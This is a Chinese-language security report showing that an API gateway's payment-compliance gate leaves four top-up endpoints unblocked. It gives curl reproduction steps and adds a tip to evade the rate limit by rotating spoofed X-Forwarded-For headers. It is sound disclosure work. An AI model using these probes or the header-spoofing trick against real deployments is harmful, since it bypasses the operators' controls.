# New API 充值族未纳入 payment_compliance 合规硬闸（闸门覆盖不全）

## 结论

实例 `payment_setting.compliance_confirmed = false` 时，语义是「支付/兑换/订阅/邀请返佣一律关闭」（由 `/api/user/topup` 的 179B 固定文案直接给出）。
实测该闸门只覆盖了：

- `POST /api/user/topup`
- `POST /api/subscription/{epay,creem,stripe}/pay`

**未覆盖**四条在线充值链路（同一实例、同一 role=1 会话）：

| 端点 | 命中回显 | 说明 |
|---|---|---|
| `POST /api/user/amount` | `200 / 35B {"data":"7.30","message":"success"}` | 按 price=7.3 真实完成计价 |
| `POST /api/user/waffo/amount` | `200 / 35B {"data":"1.00","message":"success"}` | 第二条独立渠道同样穿过闸门 |
| `POST /api/user/pay` | `200 / 50B {"data":"支付方式不存在","message":"error"}` | handler 已执行，止于渠道配置判定 |
| `POST /api/user/creem/pay` | `200 / 53B {"data":"不支持的支付渠道","message":"error"}` | 同上 |

影响：任意 role=1 用户即可让服务端完成真实计价并进入下单流程；一旦管理员事后配置任一支付通道（微信/支付宝/USDT/Waffo/Creem），这些通道将直接可用，绕过「管理员确认合规条款」这一强制前置。当前因无渠道配置而无实际资金流、无订单落库，故定 medium（合规控制被部分实现），不是鉴权缺失 —— 管理写面均正常命中 67B 角色门。

## 前置条件

1. 任一普通用户会话（`role=1` 足够；实例 `register_enabled=true` 时可自注册）。
2. 请求头 `New-Api-User: <uid>` 必须与登录 uid 一致（缺失/不一致 → `401 / 76B`）。
3. 无需任何管理员权限，无需 `payment_compliance_confirmed=true`。
4. 直连源站：`curl --noproxy '*'`（走本机/平台代理会污染结论），单线程、间隔 ≥3s 避开 `CriticalRateLimit`。

## 复现步骤

```bash
H=http://<host>:<port>
CK='-b cj.txt -H "New-Api-User: <uid>" -H "Content-Type: application/json"'
# 说明：cj.txt 为自建账号登录后的 session cookie jar
```

### 0) 会话自证（确认 role=1 且 quota=0）

```bash
curl -sS --noproxy '*' -b cj.txt -H "New-Api-User: <uid>" "$H/api/user/self"
# 期望 200，data.role=1，data.quota=0
```

### 1) 阳性对照：闸门真实在位（179B 固定文案）

```bash
curl -sS --noproxy '*' -b cj.txt -H "New-Api-User: <uid>" \
  -H 'Content-Type: application/json' -d '{"key":"zzz-notexist"}' "$H/api/user/topup"
# 200 / 179B
# {"message":"Payment, redemption, subscription, and invitation reward features are disabled.
#   The administrator must confirm compliance terms before enabling them.","success":false}

# 同族订阅通道应逐字节同形
curl -sS --noproxy '*' -b cj.txt -H "New-Api-User: <uid>" \
  -H 'Content-Type: application/json' -d '{}' "$H/api/subscription/epay/pay"
curl -sS --noproxy '*' -b cj.txt -H "New-Api-User: <uid>" \
  -H 'Content-Type: application/json' -d '{}' "$H/api/subscription/creem/pay"
curl -sS --noproxy '*' -b cj.txt -H "New-Api-User: <uid>" \
  -H 'Content-Type: application/json' -d '{}' "$H/api/subscription/stripe/pay"
```

### 2) 决定性差分：四条链路穿过闸门

```bash
# 计价链路（真实算出应付金额）
curl -sS --noproxy '*' -b cj.txt -H "New-Api-User: <uid>" \
  -H 'Content-Type: application/json' -d '{"amount":1}' "$H/api/user/amount"
# 200 / 35B {"data":"7.30","message":"success"}   ← price 由实例配置决定

# 第二条独立渠道
curl -sS --noproxy '*' -b cj.txt -H "New-Api-User: <uid>" \
  -H 'Content-Type: application/json' -d '{"amount":1}' "$H/api/user/waffo/amount"
# 200 / 35B {"data":"1.00","message":"success"}

# 下单 handler（止于渠道未配置，而非合规闸门）
curl -sS --noproxy '*' -b cj.txt -H "New-Api-User: <uid>" \
  -H 'Content-Type: application/json' -d '{"amount":1,"payment_method":"zfb"}' "$H/api/user/pay"
# 200 / 50B {"data":"支付方式不存在","message":"error"}
# 换 payment_method=wx / usdt 逐字节同形（说明是渠道配置判定）

curl -sS --noproxy '*' -b cj.txt -H "New-Api-User: <uid>" \
  -H 'Content-Type: application/json' -d '{"amount":1}' "$H/api/user/creem/pay"
# 200 / 53B {"data":"不支持的支付渠道","message":"error"}

# 参数校验层同样可达（进一步证明 handler 被完整执行）
curl -sS --noproxy '*' -b cj.txt -H "New-Api-User: <uid>" \
  -H 'Content-Type: application/json' -d '{"amount":0}' "$H/api/user/pay"
# 200 / 55B {"data":"充值数量不能小于 1","message":"error"}
```

### 3) 排除三种替代解释

```bash
# a) 端点未注册？→ 随机路径应为 404 / 115~118B「Invalid URL」
curl -sS --noproxy '*' -b cj.txt -H "New-Api-User: <uid>" "$H/api/zzz_nonexist"
# 实测 404 / 116B → 四条链路均为 200 + 业务 JSON，排除

# b) 角色门？→ 管理写面应为 67B「Unauthorized, insufficient privileges」
curl -sS --noproxy '*' -b cj.txt -H "New-Api-User: <uid>" -X POST \
  -H 'Content-Type: application/json' -d '{}' "$H/api/option/migrate_console_setting"
# 实测 67B → 四条链路均非 67B，排除

# c) 闸门是全局中间件？→ 若是，/api/user/amount 也必然 179B；实测 35B 业务 JSON，排除
```

## 判据（缺一不成立）

1. `/api/user/topup`（或 `/api/subscription/*/pay`）返回 **179B** compliance 固定文案 —— 闸门在位；
2. 同一会话下 `/api/user/amount` 返回 **35B** 且 `message=success` 并带数字型 `data`（真实计价）；
3. 四条链路既不是 404/115~118B（未注册），也不是 67B（角色门），也不是 179B（闸门）；
4. `/api/user/pay` 的拒绝文案是「支付方式不存在」/「不支持的支付渠道」——即被渠道配置拒绝，而非合规闸门拒绝。

## 失败时的常见原因

- `401 / 76B`：`New-Api-User` 头缺失或与 session uid 不匹配。
- `429 / Content-Length: 0`：`CriticalRateLimit` 触发；降速到间隔 ≥3s，或每发轮换随机 `X-Forwarded-For`（该 fork 分桶键为 `c.ClientIP()`，可被 XFF 重置）。
- `/api/user/amount` 也返回 179B：该实例已把闸门前置为通用中间件（缺陷已修复），本条不成立。
- 四条链路返回 404 / 115~118B：该分支/版本根本未实现这些路由，换实例或先做版本指纹。
- 所有请求返回 `Invalid parameters`：多数是 PowerShell `curl -d` 破坏了 JSON 引号，改用 bash curl 或 Python requests。

## 边界（诚实声明）

本条只主张「合规硬闸在该族链路上缺失」，不主张「已取得资金」。全程只读：未创建任何充值订单、未触发真实支付、未产生额度变化、未翻转 `payment_compliance_confirmed`、未新建兑换码、未修改任何配置。若要做资金面闭环，需在管理员已配置渠道的前提下另行评估出入金一致性。